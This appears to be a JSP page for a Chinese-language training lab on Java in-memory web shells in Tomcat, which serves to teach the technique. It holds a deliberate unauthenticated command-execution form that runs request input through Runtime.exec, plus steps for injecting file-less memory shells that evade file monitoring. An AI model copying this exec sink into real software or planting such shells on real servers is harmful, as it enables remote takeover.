<%@ page contentType="text/html;charset=UTF-8" language="java" %>
<%@ page import="java.io.*" %>
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <title>Java 内存马学习靶场</title>
    <style>
        body { font-family: monospace; background: #111; color: #0f0; padding: 20px; }
        pre { background: #222; padding: 10px; border-radius: 5px; }
        a { color: #0ff; }
        .panel { border: 1px solid #333; padding: 15px; margin: 10px 0; border-radius: 8px; }
    </style>
</head>
<body>
<h1>🛠️ Java 内存马学习靶场 (Tomcat 9)</h1>
<p>参考: <a href="https://xz.aliyun.com/news/18301" target="_blank">从零掌握java内存马大全</a></p>

<div class="panel">
    <h3>0. 假设前提</h3>
    <p>本页面模拟一个<strong>已存在命令执行 / 文件上传入口</strong>的场景（例如通过反序列化、上传漏洞、SSTI 等方式拿到的"落脚点"）。<br>
    内存马的核心思路是：<strong>不落盘，把恶意代码注入到运行中的 JVM 内存里</strong>，绕过文件监控。</p>
    <p>下方"命令执行沙盒"就是我们的初始落脚点，所有 payload 都从这里上传 / 触发。</p>
</div>

<div class="panel">
    <h3>1. 命令执行沙盒（模拟初始落脚点）</h3>
    <form method="GET">
        <label>cmd: <input name="cmd" value="id" style="width:300px"></label>
        <input type="submit" value="执行">
    </form>
    <%
        String cmd = request.getParameter("cmd");
        if (cmd != null && !cmd.trim().isEmpty()) {
            out.print("<pre>");
            try {
                Process p = Runtime.getRuntime().exec(cmd);
                InputStream is = p.getInputStream();
                BufferedReader br = new BufferedReader(new InputStreamReader(is));
                String line;
                while ((line = br.readLine()) != null) {
                    out.print(line + "\n");
                }
                p.waitFor();
            } catch (Exception e) {
                out.print("ERROR: " + e.getMessage());
            }
            out.print("</pre>");
        }
    %>
</div>

<div class="panel">
    <h3>2. 内存马类型导航</h3>
    <p>对应文章《从零掌握java内存马大全》的分类：</p>
    <ol>
        <li><strong>中间件系</strong>：Servlet / Filter / Listener / Valve / Upgrade / Executor</li>
        <li><strong>框架系</strong>：SpringMVC / SpringWebFlux</li>
        <li><strong>其他</strong>：WebSocket / Java Agent</li>
    </ol>
    <p>本靶场 payload 目录：<code>/payloads/</code>，注入后会生成内存马，需用密码/header 触发。</p>
</div>

<div class="panel">
    <h3>3. 复现步骤（简化版）</h3>
    <pre>
1. 通过"命令执行沙盒"确认拿到落脚点
2. 上传 payload 目录中的内存马 jsp 到 webapp（或用其他方式写入字节码）
3. 访问该 jsp 完成"内存注入"，此时关闭 jsp 文件，内存马依然存活
4. 用约定的 header/参数触发内存马（如 cmd=whoami）
5. 重启 Tomcat → 内存马消失（理解"重启失效"这一特性）
    </pre>
</div>

<p style="color:#666">学习用途靶场 | 仅在授权环境使用</p>
</body>
</html>
